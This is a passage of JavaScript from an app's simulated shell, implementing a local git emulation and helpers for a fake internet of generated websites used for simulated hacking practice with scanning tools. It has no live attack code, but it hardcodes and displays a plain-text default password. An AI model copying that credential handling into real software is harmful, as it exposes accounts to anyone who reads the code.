    for (const seg of s.split('/')) { if (!seg || seg === '.') continue; if (seg === '..') parts.pop(); else parts.push(seg); }
    return parts.join('/');
  }
  /* every loaded file in the app, by path inside the app (a file still arriving is left out, not counted as empty) */
  function workFiles() {
    const all = flat(room ? room.snapshot().tree : {}).files, out = {};
    for (const [p, text] of Object.entries(all)) { const rel = strip(p); if (!pending.has(rel)) out[rel] = text; }
    return out;
  }
  /* what is different from the newest commit. In a repository with no commits yet that is what this shell changed. */
  function workingChanges() {
    const S = repoStore();
    const repo = S && S.unlocked() ? S.current() : null;
    const out = {};
    if (repo && S.head(repo)) {
      const tree = S.treeOf(repo), work = workFiles();
      /* the files the repository already holds, plus anything this shell made: the rest of the app is not in this
         repository, so git does not report every app file as untracked (`git add <path>` still adds one) */
      for (const rel of Object.keys(tree)) {
        /* a tracked file missing from the app tree is not "deleted": the repository can hold files that live only
           in it (a README written in the tab). Only a file this shell removed counts as removed. */
        if (rel in work) { if (tree[rel] !== work[rel]) out[rel] = work[rel]; }
        else if (overlay.removed.includes(rel)) out[rel] = null;
      }
      for (const [rel, text] of Object.entries(overlay.files)) if (!(rel in tree)) out[rel] = text;
      for (const rel of overlay.removed) if (rel in tree) out[rel] = null;
      /* files this shell saved or removed after they reached the disk are its changes too */
      for (const rel of overlay.written) if (!(rel in tree) && rel in work) out[rel] = work[rel];
      for (const rel of overlay.deleted) if (rel in tree && !(rel in work)) out[rel] = null;
      return out;
    }
    const work = workFiles();
    for (const [rel, text] of Object.entries(overlay.files)) out[rel] = text;
    for (const rel of overlay.removed) out[rel] = null;
    for (const rel of overlay.written) if (rel in work) out[rel] = work[rel];
    for (const rel of overlay.deleted) out[rel] = null;
    return out;
  }

  const MOUNDHUB_ORIGIN = 'https://moundhub.com';
  const hubRepoUrl = repo => MOUNDHUB_ORIGIN + '/moundshroud/' + ((repo && (repo.slug || repo.name)) || 'repo') + '.git';
  function isMoundHubUrl(raw) {
    const s = String(raw == null ? '' : raw).trim();
    if (!s) return true;
    return /^(?:https?:\/\/)?(?:www\.)?moundhub\.com(?:\/[^\s]*)?$/i.test(s);
  }
  function looksLikeUrl(raw) {
    const s = String(raw == null ? '' : raw).trim();
    return /^[a-z][a-z0-9+.-]*:\/\//i.test(s) || /^git@/i.test(s) || /^[^/\s]+@[^/\s]+:/i.test(s) || /^[a-z0-9-]+(?:\.[a-z0-9-]+)+\b/i.test(s);
  }
  function normalizeMoundHubUrl(raw, repo) {
    const s = String(raw == null ? '' : raw).trim();
    if (!s) return hubRepoUrl(repo);
    const p = s.replace(/^(?:https?:\/\/)?(?:www\.)?moundhub\.com\/?/i, '').replace(/^\/+/, '');
    return MOUNDHUB_ORIGIN + '/' + (p || ('moundshroud/' + ((repo && repo.slug) || 'repo') + '.git'));
  }
  function refreshMoundHubFrames() {
    try {
      document.querySelectorAll('iframe').forEach(fr => {
        try { if (fr.contentWindow && fr.contentWindow.MoundHub && fr.contentWindow.MoundHub.paint) fr.contentWindow.MoundHub.paint(); } catch (e) { }
      });
    } catch (e) { }
  }
  const hubOnlyError = (verb, repo) =>
    'fatal: moundshell git only ' + verb + ' MoundHub (' + MOUNDHUB_ORIGIN + ') in the app\'s browser.\n' +
    'External git servers and other websites are blocked here.' +
    (repo ? '\nUse: ' + hubRepoUrl(repo) : '\nOpen the Browser and go to ' + MOUNDHUB_ORIGIN + '.');

  function gitCommand(raw) {
    const trimmed = String(raw == null ? '' : raw).trim();
    if (!/^git(?:\s|$)/.test(trimmed)) return null;
    /* piped/chained lines (e.g. `git log --oneline | head -n 5`) route through room.run -> C.git -> runGitArgs */
    if (/[|;&>]/.test(trimmed.replace(/"(?:\\.|[^"\\])*"|'[^']*'/g, ''))) return null;
    return runGitArgs(argvOf(raw).slice(1));
  }

  function runGitArgs(args) {
    const S = repoStore();
    if (!S) return null;
    const listArgs = Array.isArray(args) ? args.map(x => String(x == null ? '' : x)) : [];
    const sub = listArgs[0] || 'status', rest = listArgs.slice(1);
    if (sub === 'help' || sub === '--help' || sub === '-h') {
      return ['git in moundshell — strictly connected to MoundHub (' + MOUNDHUB_ORIGIN + ') in the app\'s browser.',
        '  git init [name]          make a repository on MoundHub',
        '  git clone <url|slug>     load a MoundHub repository into this shell',
        '  git status               what has changed since the newest MoundHub commit',
        '  git add -A | <path>      stage your changes',
        '  git commit -m "…"        save a commit to MoundHub',
        '  git push                 push the newest commit to MoundHub',
        '  git push --github [name] push MoundHub repo to GitHub with Co-authored-by credits',
        '  git collaborators        list collaborators who will be credited on GitHub',
        '  git collaborator add <name> [github-user] | remove <name>',
        '  git fetch | git pull     sync from MoundHub into this shell',
        '  git log --oneline        the commit history on MoundHub',
        '  git branch | git remote -v | git remote add origin https://moundhub.com/moundshroud/<repo>.git',
        '  git diff | git show | git open'].join('\n');
    }
    if (sub === 'open') {
      const inCyber = typeof A !== 'undefined' && A.cur === 'cyber' && A.cyberDesktop && A.cyberDesktop.api && A.cyberDesktop.api.openSite;
      if (inCyber) A.cyberDesktop.api.openSite(MOUNDHUB_ORIGIN);
      else if (typeof A !== 'undefined' && A.lib && A.lib.hub) A.lib.hub();
      return 'Opened MoundHub (' + MOUNDHUB_ORIGIN + ') in the Browser.';
    }
    if (!S.unlocked()) return 'fatal: repositories are locked.\nOpen the Browser, go to ' + MOUNDHUB_ORIGIN + ' and enter the password there (the first one is Moundshroud), then try again.';
    if (sub === 'init') {
      const name = rest.find(x => !/^-/.test(x)) || cwdParts().slice(-1)[0] || 'app';
      const made = S.create({ name });
      const url = hubRepoUrl(made);
      S.setRemote(made.id, 'origin', url);
      staged.clear();
      refreshMoundHubFrames();
      return 'Initialized empty MoundHub repository ' + made.name + ' (branch main).\nRemote origin → ' + url + '\nOpen the Browser and go to ' + MOUNDHUB_ORIGIN + ' to view it.';
    }
    if (sub === 'clone') {
      const target = rest.find(x => !/^-/.test(x)) || '';
      if (!target) return 'usage: git clone https://moundhub.com/moundshroud/<repo>.git   (or: git clone <repo-slug>)';
      if (looksLikeUrl(target) && !isMoundHubUrl(target)) return hubOnlyError('clones from');
      const slug = target.replace(/^(?:https?:\/\/)?(?:www\.)?moundhub\.com\/?/i, '')
        .replace(/\.git$/i, '').split('/').filter(Boolean).pop() || '';
      const found = S.list().find(r => r.slug.toLowerCase() === slug.toLowerCase() || r.name.toLowerCase() === slug.toLowerCase());
      if (!found) return 'fatal: repository \'' + target + '\' not found on MoundHub (' + MOUNDHUB_ORIGIN + ').\nAvailable on MoundHub: ' + (S.list().map(r => r.slug).join(', ') || '(none yet — run `git init <name>`)');
      S.setCurrent(found.id);
      const files = S.treeOf(found);
      const incoming = {};
      let n = 0;
      for (const [rel, text] of Object.entries(files)) {
        incoming[PREFIX + rel] = String(text == null ? '' : text);
        overlay.files[rel] = String(text == null ? '' : text);
        n++;
      }
      if (room && room.applyFiles && n) {
        room.applyFiles(incoming, []);
        snapshot = flat(room.snapshot().tree);
      }
      if (n) writeOverlay(overlay);
      staged.clear();
      refreshMoundHubFrames();
      return 'Cloning from ' + hubRepoUrl(found) + '…\nChecked out ' + n + ' file' + (n === 1 ? '' : 's') + ' from MoundHub repository \'' + found.name + '\' (branch ' + found.branch + ').';
    }
    const repo = S.current();
    if (!repo) return 'fatal: not a git repository (or any of the parent directories): .git\nRun `git init <name>` to make one on MoundHub (' + MOUNDHUB_ORIGIN + ', in the Browser).';
    const head = S.head(repo), tree = S.treeOf(repo);

    if (sub === 'status') {
      const changes = workingChanges();
      const stagedList = [...staged].filter(rel => rel in changes);
      const left = Object.keys(changes).filter(rel => !staged.has(rel));
      const out = ['On branch ' + repo.branch, head ? 'Your branch is up to date with \'origin/' + repo.branch + '\' (' + MOUNDHUB_ORIGIN + ').' : 'No commits yet (MoundHub: ' + hubRepoUrl(repo) + ')'];
      if (stagedList.length) {
        out.push('', 'Changes to be committed:', '  (use "git restore --staged <file>…" to unstage)');
        for (const rel of stagedList.slice(0, 60)) out.push('\t' + (changes[rel] == null ? 'deleted:    ' : (rel in tree ? 'modified:   ' : 'new file:   ')) + rel);
        if (stagedList.length > 60) out.push('\t…and ' + (stagedList.length - 60) + ' more');
      }
      if (left.length) {
        const gone = left.filter(rel => changes[rel] == null), fresh = left.filter(rel => changes[rel] != null && !(rel in tree)), mod = left.filter(rel => changes[rel] != null && rel in tree);
        if (mod.length || gone.length) {
          out.push('', 'Changes not staged for commit:', '  (use "git add <file>…" to update what will be committed)');
          for (const rel of mod.concat(gone).slice(0, 60)) out.push('\t' + (changes[rel] == null ? 'deleted:    ' : 'modified:   ') + rel);
        }
        if (fresh.length) {
          out.push('', 'Untracked files:', '  (use "git add <file>…" to include in what will be committed)');
          for (const rel of fresh.slice(0, 60)) out.push('\t' + rel);
          if (fresh.length > 60) out.push('\t…and ' + (fresh.length - 60) + ' more');
        }
      }
      if (!stagedList.length && !left.length) out.push('', 'nothing to commit, working tree clean');
      out.push('', '(MoundHub only: ' + MOUNDHUB_ORIGIN + ' · only files in this repository and files this shell changed are listed)');
      return out.join('\n');
    }

    if (sub === 'add') {
      const paths = rest.filter(x => !/^-/.test(x));
      const changes = workingChanges(), work = workFiles();
      const all = !paths.length || rest.includes('-A') || rest.includes('--all') || paths.some(p => p === '.' || p === './');
      let n = 0, missing = '';
      if (all) { for (const rel of Object.keys(changes)) if (!staged.has(rel)) { staged.add(rel); n++; } }
      else for (const p of paths) {
        const rel = normRel(p);
        const hits = rel ? Object.keys(changes).filter(r => r === rel || r.startsWith(rel + '/')) : Object.keys(changes);
        const named = rel ? Object.keys(work).filter(r => r === rel || r.startsWith(rel + '/')) : [];
        if (!hits.length && !named.length && !(rel in tree)) { missing = rel; continue; }
        for (const h of new Set(hits.concat(named))) if (!staged.has(h)) { staged.add(h); n++; }
      }
      if (!n) return missing ? 'fatal: pathspec \'' + missing + '\' did not match any files' : 'Nothing to add: ' + (paths.length ? 'those files are unchanged.' : 'nothing in this shell has changed.');
      return 'staged ' + n + ' file' + (n === 1 ? '' : 's') + '.';
    }

    if (sub === 'commit') {
      let msg = '';
      for (let i = 0; i < rest.length; i++) {
        const a = rest[i];
        if (a === '-m' || a === '--message') { msg = rest[i + 1] || ''; i++; }
        else if (/^--message=/.test(a)) msg = a.slice(10);
        else if (/^-m./.test(a)) msg = a.slice(2);
      }
      if (rest.includes('-a') || rest.includes('-am') || rest.includes('--all')) for (const rel of Object.keys(workingChanges())) staged.add(rel);
      const work = workFiles(), changes = {};
      let n = 0;
      for (const rel of staged) {
        if (!(rel in work)) { if (rel in tree) { changes[rel] = null; n++; } continue; }
        changes[rel] = work[rel]; n++;
      }
      if (!n) return 'nothing to commit (use "git add" to stage files) — no file in this shell has changed.';
      const made = S.commit(repo.id, msg || 'Update from moundshell', changes);
      if (made && made.error) {
        if (/nothing to commit/i.test(made.error)) { staged.clear(); return 'nothing to commit, working tree clean'; }
        return 'error: ' + made.error;
      }
      staged.clear();
      refreshMoundHubFrames();
      const count = Object.keys(made.changes || {}).length;
      return '[' + repo.branch + ' ' + made.short + '] ' + made.msg + '\n ' + count + ' file' + (count === 1 ? '' : 's') + ' changed — saved to MoundHub (' + hubRepoUrl(repo) + ')';
    }

    if (sub === 'collaborators' || sub === 'collaborator' || sub === 'collab') {
      const act = (rest[0] || '').toLowerCase();
      if (sub === 'collaborators' || !act || act === 'list' || act === 'ls') {
        const list = S.collaborators ? S.collaborators(repo.id) : [];
        if (!list.length) return 'No collaborators recorded on ' + repo.name + ' yet.\nAdd one: git collaborator add "Alex" octocat';
        return 'Collaborators on ' + repo.name + ' (credited via Co-authored-by on GitHub push):\n' +
          list.map(c => '  • ' + c.name + (c.login ? ' (@' + c.login + ')' : '') + (c.edits ? ' — ' + c.edits + ' edit' + (c.edits === 1 ? '' : 's') : '') + (c.noreply ? ' <' + c.noreply + '>' : '')).join('\n');
      }
      if (act === 'add') {
        const nameArg = rest[1] || '';
        const ghArg = (rest[2] || '').replace(/^@/, '');
        if (!nameArg && !ghArg) return 'usage: git collaborator add <name> [github-username]';
        return (async () => {
          const login = ghArg || (rest.length === 2 && /^[A-Za-z0-9-]+$/.test(nameArg) ? nameArg : '');
          let noreply = login ? (login + '@users.noreply.github.com') : '';
          let fullName = nameArg || login;
          if (login) {
            try {
              const res = await fetch('/api/github/lookup?user=' + encodeURIComponent(login)).then(r => r.json());
              if (res && res.ok) { if (!nameArg) fullName = res.name || res.login; if (res.noreply) noreply = res.noreply; }
            } catch (e) { }
          }
          S.addCollaborator(repo.id, { name: fullName, login, noreply, edits: 1 });
          refreshMoundHubFrames();
          return 'Added collaborator ' + fullName + (login ? ' (@' + login + ' · ' + noreply + ')' : '') + ' to ' + repo.name + '.';
        })();
      }
      if (act === 'remove' || act === 'rm' || act === 'del') {
        const who = rest.slice(1).join(' ').trim();
        if (!who) return 'usage: git collaborator remove <name-or-github-username>';
        S.removeCollaborator(repo.id, who);
        refreshMoundHubFrames();
        return 'Removed collaborator "' + who + '" from ' + repo.name + '.';
      }
      return 'usage: git collaborators | git collaborator add <name> [github-user] | git collaborator remove <name>';
    }

    if (sub === 'github' || (sub === 'push' && rest.includes('--github'))) {
      const nonFlags = rest.filter(x => !/^-/.test(x));
      const ghName = nonFlags[0] || repo.slug || repo.name;
      const isPublic = rest.includes('--public');
      return (async () => {
        const files = S.treeOf(repo);
        if (!Object.keys(files).length) return 'error: nothing to push — commit files to MoundHub first (`git add -A && git commit -m "…"`).';
        const c = head ? S.byId(repo, head) : null;
        const collaborators = S.collaborators ? S.collaborators(repo.id) : [];
        try {
          const res = await fetch('/api/github/push', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              name: ghName, description: repo.desc || '', private: !isPublic,
              branch: repo.branch || 'main', message: (c && c.msg) || 'Push from MoundShell',
              files, collaborators
            })
          }).then(r => r.json());
          if (!res || !res.ok) return 'error: ' + ((res && res.error) || 'GitHub push failed.');
          S.setRemote(repo.id, 'origin', res.cloneUrl || res.url);
          S.push(repo.id);
          S.noteGithub(repo.id, { url: res.url, sha: res.sha, branch: res.branch });
          refreshMoundHubFrames();
          return 'Pushed ' + String(res.sha).slice(0, 7) + ' to ' + res.url + ' (' + res.branch + ')' +
            (res.coAuthors ? ('\nCredited ' + res.coAuthors + ' co-author' + (res.coAuthors === 1 ? '' : 's') + ' via Co-authored-by.') : '');
        } catch (e) { return 'error: ' + (e && e.message || e); }
      })();
    }

    if (sub === 'push') {
      const nonFlags = rest.filter(x => !/^-/.test(x));
      if (nonFlags.some(x => looksLikeUrl(x) && !isMoundHubUrl(x))) return hubOnlyError('pushes to', repo);
      const want = nonFlags[0];
      const remoteName = want && !looksLikeUrl(want) ? want : 'origin';
      const existing = S.remote(repo.id, remoteName);
      if (existing && existing.url && !isMoundHubUrl(existing.url)) return hubOnlyError('pushes to', repo);
      if (!existing || !existing.url) S.setRemote(repo.id, remoteName, want && isMoundHubUrl(want) ? normalizeMoundHubUrl(want, repo) : hubRepoUrl(repo));
      const out = S.push(repo.id, remoteName);
      if (out && out.error) return 'error: ' + out.error;
      refreshMoundHubFrames();
      const where = (out.remote && out.remote.url) || hubRepoUrl(repo);
      return 'Enumerating objects: done.\nTo ' + where + '\n   ' + out.commit.short + '  ' + repo.branch + ' → ' + repo.branch + '\nPushed ' + out.commit.short + ' (' + out.commit.msg + ') to MoundHub in the Browser.';
    }

    if (sub === 'fetch' || sub === 'pull') {
      const nonFlags = rest.filter(x => !/^-/.test(x));
      if (nonFlags.some(x => looksLikeUrl(x) && !isMoundHubUrl(x))) return hubOnlyError(sub === 'pull' ? 'pulls from' : 'fetches from', repo);
      const want = nonFlags[0];
      const remoteName = want && !looksLikeUrl(want) ? want : 'origin';
      const existing = S.remote(repo.id, remoteName);
      if (existing && existing.url && !isMoundHubUrl(existing.url)) return hubOnlyError(sub === 'pull' ? 'pulls from' : 'fetches from', repo);
      const url = (existing && existing.url) || hubRepoUrl(repo);
      if (!head) return 'From ' + url + '\n(no commits on MoundHub yet for ' + repo.name + ')';
      const c = S.byId(repo, head);
      if (sub === 'fetch') return 'From ' + url + '\n * branch            ' + repo.branch + ' -> FETCH_HEAD (' + (c ? c.short + ' ' + c.msg : head) + ')';
      const files = S.treeOf(repo);
      const incoming = {};
      let n = 0;
      for (const [rel, text] of Object.entries(files)) {
        incoming[PREFIX + rel] = String(text == null ? '' : text);
        overlay.files[rel] = String(text == null ? '' : text);
        n++;
      }
      if (room && room.applyFiles && n) {
        room.applyFiles(incoming, []);
        snapshot = flat(room.snapshot().tree);
      }
      if (n) writeOverlay(overlay);
      return 'From ' + url + '\nUpdating ' + (c ? c.short : head) + ' (' + (c ? c.msg : '') + ')\nSynced ' + n + ' file' + (n === 1 ? '' : 's') + ' from MoundHub.';
    }

    if (sub === 'log') {
      const list = S.log(repo.id, 20);
      if (!list.length) return 'fatal: your current branch \'' + repo.branch + '\' does not have any commits yet';
      const one = rest.includes('--oneline');
      return list.map(c => one ? c.short + ' ' + c.msg
        : 'commit ' + c.id + '\nAuthor: ' + c.author + ' <' + c.email + '>\nDate:   ' + new Date(c.at).toString() + '\n\n    ' + c.msg + '\n').join(one ? '\n' : '\n');
    }

    if (sub === 'branch') return '* ' + repo.branch + (repo.commits.length ? '' : '\n  (no commits yet)');

    if (sub === 'remote') {
      const action = rest[0];
      if (action === 'add' || action === 'set-url') {
        const n = rest[1] || 'origin', url = rest[2] || '';
        if (url && !isMoundHubUrl(url)) return hubOnlyError('connects to', repo);
        const norm = normalizeMoundHubUrl(url, repo);
        S.setRemote(repo.id, n, norm);
        refreshMoundHubFrames();
        return 'remote ' + n + ' → ' + norm + ' (MoundHub)';
      }
      if (action === 'remove' || action === 'rm') {
        S.removeRemote(repo.id, rest[1] || 'origin');
        refreshMoundHubFrames();
        return 'removed remote ' + (rest[1] || 'origin');
      }
      const list = (repo.remotes && repo.remotes.length) ? repo.remotes : [{ name: 'origin', url: hubRepoUrl(repo) }];
      const v = rest.includes('-v');
      return list.map(r => {
        const u = isMoundHubUrl(r.url) ? normalizeMoundHubUrl(r.url, repo) : hubRepoUrl(repo);
        return v ? r.name + '\t' + u + ' (fetch)\n' + r.name + '\t' + u + ' (push)' : r.name + '\t' + u;
      }).join('\n');
    }

    if (sub === 'diff') {
      const work = workFiles(), rels = staged.size ? [...staged] : Object.keys(workingChanges());
      const out = [];
      for (const rel of rels.slice(0, 40)) {
        const before = rel in tree ? String(tree[rel]) : null, after = rel in work ? String(work[rel]) : null;
        if (before === after) continue;
        out.push('diff --git a/' + rel + ' b/' + rel);
        if (before == null) out.push('new file mode 100644');
        if (after == null) out.push('deleted file mode 100644');
        if (before != null) out.push('--- a/' + rel);
        if (after != null) out.push('+++ b/' + rel);
        const bl = before == null ? [] : before.split('\n'), al = after == null ? [] : after.split('\n');
        out.push('@@ -' + (bl.length ? 1 : 0) + ',' + bl.length + ' +' + (al.length ? 1 : 0) + ',' + al.length + ' @@');
        for (const l of bl.slice(0, 150)) out.push('-' + l);
        for (const l of al.slice(0, 150)) out.push('+' + l);
      }
      return out.join('\n') || 'no changes';
    }

    if (sub === 'show') {
      const c = head ? S.byId(repo, head) : null;
      if (!c) return 'fatal: your current branch does not have any commits yet';
      return 'commit ' + c.id + '\nAuthor: ' + c.author + ' <' + c.email + '>\n\n    ' + c.msg + '\n\n' + Object.keys(c.changes || {}).map(rel => '    ' + rel).join('\n');
    }

    if (sub === 'restore' || sub === 'reset') {
      if (rest.includes('--staged')) {
        const want = rest.filter(x => !/^-/.test(x));
        if (!want.length) staged.clear(); else for (const p of want) staged.delete(normRel(p));
        return 'unstaged.';
      }
      return 'reset is not available here: commits are already saved on MoundHub (' + MOUNDHUB_ORIGIN + ').';
    }

    return 'git: \'' + sub + '\' is not available in this shell. MoundHub git supports: init, clone, status, add, commit, push, fetch, pull, log, branch, remote, diff, show, restore, open.';
  }

  /* ---- the Browser and the offline libraries it holds --------------------------------------------------------- */
  /* The shell can see what the Browser has on this PC: the libraries you imported by their page source (kept in
     data/my-library and served at /api/lib/mine/<id>.html) and the reference libraries that came with the app.
     Reading a page really fetches it from this app's own server: every byte is on this computer, and nothing leaves it. */
  async function browserItems() {
    const items = [];
    try {
      const r = await fetch('/api/lib/mine', { cache: 'no-store' });
      const d = await r.json();
      for (const lib of (d && d.libraries) || []) {
        items.push({ kind: 'mine', id: lib.id, title: lib.title || lib.id, url: '/api/lib/mine/' + lib.id + '.html', bytes: lib.bytes || 0, at: lib.at || 0 });
      }
    } catch (e) { /* no imports yet */ }
    try {
      const r = await fetch('/api/lib/books', { cache: 'no-store' });
      const d = await r.json();
      for (const book of (d && d.books) || []) {
        items.push({ kind: 'book', id: book.name, title: book.title || book.name, url: '', mb: book.sizeMB || 0, category: book.category || '' });
      }
    } catch (e) { /* no bundled libraries */ }
    items.forEach((item, i) => { item.n = i + 1; });
    return items;
  }
  /* the Cyber Desktop's fake internet, seen from the moundshell: every website in the Cyber Desktop browser — all
     generated sites (both safe and booby-trapped with fake viruses), any custom domain, search.moundshroud.example,
     moundhub.com, imported libraries and reference books — resolves through one mapper so every moundshell command
     answers accurately for every site. */
  const HUB_HOST = 'moundhub.com';
  const isHubTarget = raw => {
    const s = String(raw == null ? '' : raw).trim().toLowerCase();
    return /^(?:https?:\/\/)?(?:www\.)?moundhub\.com(?:\/|$)/i.test(s) || s === 'moundhub' || s === '/web/moundhub.html';
  };
  function fakeWorld() {
    const CW = (typeof A !== 'undefined' && A && A.cyberWeb) || (typeof window !== 'undefined' && window.A && window.A.cyberWeb) || null;
    if (!CW) return { CW: null, sites: [] };
    try { if (CW.ensure) CW.ensure(); } catch (e) { }
    let sites = [];
    try { sites = (CW.all ? CW.all() : []) || []; } catch (e) { sites = []; }
    return { CW, sites };
  }
  /* ---- the sanctuary rule: church websites cannot be hacked from this shell -------------------------------- */
  /* The fake internet's churches are off limits: a small module holds the list of KJV verses and the popup storm, and
     every site tool below asks it first. Nothing is sent anywhere — the popups are DIVs inside this page. */
  function churchApi() { return (typeof A !== 'undefined' && A && A.cyberChurch) || null; }
  function isChurchSite(site) { const C = churchApi(); try { return !!(C && site && C.isChurch(site)); } catch (e) { return false; } }
  function sanctuary(tool, site) {
    const C = churchApi();
    return C ? C.punish(tool, site) : '\u26ea This is a church website — no tool in this shell will touch it.';
  }
  function currentBrowserUrl() {
    try {
      const lib = typeof A !== 'undefined' ? A.lib : null;
      const cur = lib && lib.current ? lib.current() : null;
      return (cur && cur.url) || '';
    } catch (e) { return ''; }
  }
  function hubSiteObject() {
    const S = repoStore();
    const unlocked = !!(S && S.unlocked && S.unlocked());
    const repos = unlocked && S.list ? S.list() : [];
    return {
      id: -1, hub: true, brand: 'MoundHub', host: HUB_HOST, ip: '127.0.0.1', kind: 'Repositories',
      tagline: 'Your local git repositories, shared with moundshell.', token: 'moundhub',
      trapped: false, virus: null,
      cat: { id: 'hub', icon: '🔖', label: 'Repositories', route: '/repos', routeLabel: 'Repositories' },
      users: [{ id: 1, name: 'moundshroud', email: 'moundshroud@moundhub.com', role: 'admin', api_key: 'local-store-only' }],
      items: repos.map(r => ({ name: r.name, price: '0.00', stock: (r.commits || []).length })),
      posts: [], orders: [], adminPath: '/settings', adminLogin: 'moundshroud', adminPass: '',
      apiKey: '', flag: '', session: { admin: unlocked }, createdAt: Date.now()
    };
  }
  function serveHub(path) {
    const S = repoStore();
    const unlocked = !!(S && S.unlocked && S.unlocked());
    const repos = unlocked && S.list ? S.list() : [];
    const clean = String(path || '/').split('?')[0];
    if (clean === '/robots.txt') return { status: 200, type: 'text/plain', body: 'User-agent: *\nDisallow: /settings\nAllow: /\n' };
    if (clean === '/api/repos') {
      return unlocked
        ? { status: 200, type: 'application/json', body: JSON.stringify(repos.map(r => ({ id: r.id, name: r.name, slug: r.slug, branch: r.branch, commits: (r.commits || []).length })), null, 2) }
        : { status: 401, type: 'application/json', body: '{"error":"MoundHub is locked — unlock at https://moundhub.com"}' };
    }
    const list = unlocked
      ? (repos.length ? '<ul>' + repos.map(r => '<li><b>' + esc(r.name) + '</b> (branch ' + esc(r.branch) + ', ' + (r.commits || []).length + ' commits)</li>').join('') + '</ul>'
        : '<p>Unlocked — no repositories yet. Run <code>git init &lt;name&gt;</code> in moundshell.</p>')
      : '<p>Locked. Open <b>https://moundhub.com</b> in the Browser and sign in (default password: <code>Moundshroud</code>).</p>';
    return {
      status: 200, type: 'text/html',
      body: '<!doctype html><html><head><title>MoundHub</title></head><body><h1>MoundHub</h1><p>Local repository site shared with moundshell git.</p>' + list + '</body></html>'
    };
  }
  function splitTargetPath(raw) {
    const clean = String(raw == null ? '' : raw).trim().replace(/^[a-z]+:\/\//i, '').split('#')[0];
    const cut = clean.indexOf('/');
    const hostPort = (cut < 0 ? clean : clean.slice(0, cut)).toLowerCase().replace(/^www\./, '');
    return { host: hostPort.replace(/:\d+$/, ''), path: cut < 0 || !clean.slice(cut) ? '/' : clean.slice(cut) };
  }
  function fakePick(CW, want, opts) {
    const key = String(want == null ? '' : want).trim();
    if (!key) return null;
    if (/^(?:current|@current|active|here)(?:[\/?#]|$)/i.test(key)) {
      const cur = currentBrowserUrl();
      if (!cur) return null;
      /* current/robots.txt or current?q=bank: the open tab, plus a path on that same site */
      const tail = key.replace(/^(?:current|@current|active|here)/i, '');
      return fakePick(CW, cur.replace(/\/+$/, '') + (tail.charAt(0) === '?' ? '/' + tail : tail), opts);
    }
    if (isHubTarget(key)) {
      const p = splitTargetPath(key).path;
      return { site: hubSiteObject(), path: p || '/', hub: true };
    }
    if (!CW) return null;
    if (/^\d+$/.test(key)) return null;
    if (CW.resolve) {
      const hit = CW.resolve(key, opts);
      if (hit && hit.site) return hit;
    }
    try { const at = CW.locate(key.replace(/^https?:\/\//i, '')); if (at && at.site) return at; } catch (e) { }
    try { const site = CW.find(key); return site ? { site, path: splitTargetPath(key).path || '/' } : null; } catch (e) { return null; }
  }
  function serveTarget(at, method) {
    if (!at || !at.site) return { status: 404, type: 'text/plain', body: 'not found' };
    if (at.hub || at.site.hub) return serveHub(at.path || '/');
    const world = fakeWorld();
    return world.CW && world.CW.serve ? world.CW.serve(at.site, at.path || '/', method || 'GET') : { status: 503, type: 'text/plain', body: 'fake internet unavailable' };
  }
  /* No listing, header or page read announces a trap: a site only gives itself away to the scan tools
     (`virus scan`, nikto, gobuster, whatweb, nmap) or by reading the script it injects. */
  const TRAP_SCAN_HINT = 'There is no index of infected websites — that is the point of the exercise. Scan one instead:\n' +
    '  virus scan <host|current>          check one site for a simulated pop-up trap\n' +
    '  nikto -h <host>                    a scanner\'s view of the same page\n' +
    '  whatweb <host> · gobuster dir -u https://<host>    the stack and every route it serves';
  const trapTag = () => '';
  /* the library a page belongs to, from the Browser's own numbering, so the shell and the address bar agree */
  function libOfUrl(url) {
    try { const lib = typeof A !== 'undefined' ? A.lib : null; return lib && lib.libraryOf ? lib.libraryOf(url) : null; } catch (e) { return null; }
  }
  const libLine = info => info ? 'Library ' + (info.no || '?') + ' · ' + info.name + (info.note ? ' (' + info.note + ')' : '') : 'not in a library';
  function fakeRead(item, source) {
    const world = fakeWorld();
    if (!item.hub && !world.CW) return 'The fake internet is not loaded yet — try again in a moment.';
    const at = item.site ? { site: item.site, path: item.path || '/', hub: !!item.hub || !!item.site.hub } : fakePick(world.CW, item.id);
    if (!at) return 'browser: that site is not on the fake internet. Type browser for the list, or browser read web for a random site.';
    const r = serveTarget(at, 'GET');
    const html = String(r.body == null ? '' : r.body), facts = pageFacts(html);
    const url = 'https://' + at.site.host + (at.path || '/');
    const head = ['HTTP ' + r.status + ' · ' + (r.type || 'text/html') + ' · ' + fmtBytes(html.length) + ' · ' + url + (at.site.ip ? ' (' + at.site.ip + ')' : ''),
      'Library: ' + libLine(libOfUrl(url)),
      'Title: ' + (facts.title || at.site.brand || '(none)'),
      'Page: ' + facts.h1 + ' h1 · ' + facts.h2 + ' h2 · ' + facts.links + ' links · ' + facts.forms + ' form' + (facts.forms === 1 ? '' : 's') +
      ' · ' + facts.inputs + ' inputs · ' + facts.scripts + ' script' + (facts.scripts === 1 ? '' : 's')]

      .concat([at.hub || at.site.hub
        ? 'MoundHub: the app\'s own local repository website (shared with moundshell git).'
        : 'A generated site from the Cyber Desktop\'s fake internet: invented here, and nothing was contacted.', '']).join('\n');
    if (source || !/html/i.test(r.type || 'text/html')) return head + html.slice(0, 6000) + (html.length > 6000 ? '\n… ' + fmtBytes(html.length - 6000) + ' more (browser read gives the text)' : '');
    const text = pageText(html), lines = text.split('\n');
    return head + (lines.length > 80 ? lines.slice(0, 80).join('\n') + '\n… ' + (lines.length - 80) + ' more lines' : text);
  }
  function browserPick(items, want) {
    const key = String(want == null ? '' : want).trim();
    if (!key) return null;
    if (/^\d+$/.test(key)) return items[+key - 1] || null;
    const low = key.toLowerCase();
    const page = item => (item.kind === 'mine' ? item.url : '/wiki/random?content=' + item.id).toLowerCase();
    return items.find(item => String(item.id).toLowerCase() === low || String(item.title).toLowerCase() === low) ||
      items.find(item => page(item).includes(low) || String(item.title).toLowerCase().includes(low)) || null;
  }
  const fmtWhen = at => { try { return new Date(at).toLocaleDateString(); } catch (e) { return ''; } };

  function browserList(items, fake) {
    const mine = items.filter(item => item.kind === 'mine'), books = items.filter(item => item.kind === 'book');
    const out = ['THE BROWSER ON THIS COMPUTER — offline material and Cyber Desktop websites, every byte on this PC', ''];
    const curUrl = currentBrowserUrl();
    if (curUrl) {
      const curAt = fake && fake.CW ? fakePick(fake.CW, curUrl, { create: false }) : null;
      out.push('  CURRENTLY OPEN: ' + curUrl + (curAt && curAt.site ? '  (' + curAt.site.brand + ')' : ''), '');
    }
    if (mine.length) {
      out.push('  YOUR LIBRARIES — imported by their page source (' + mine.length + ')');
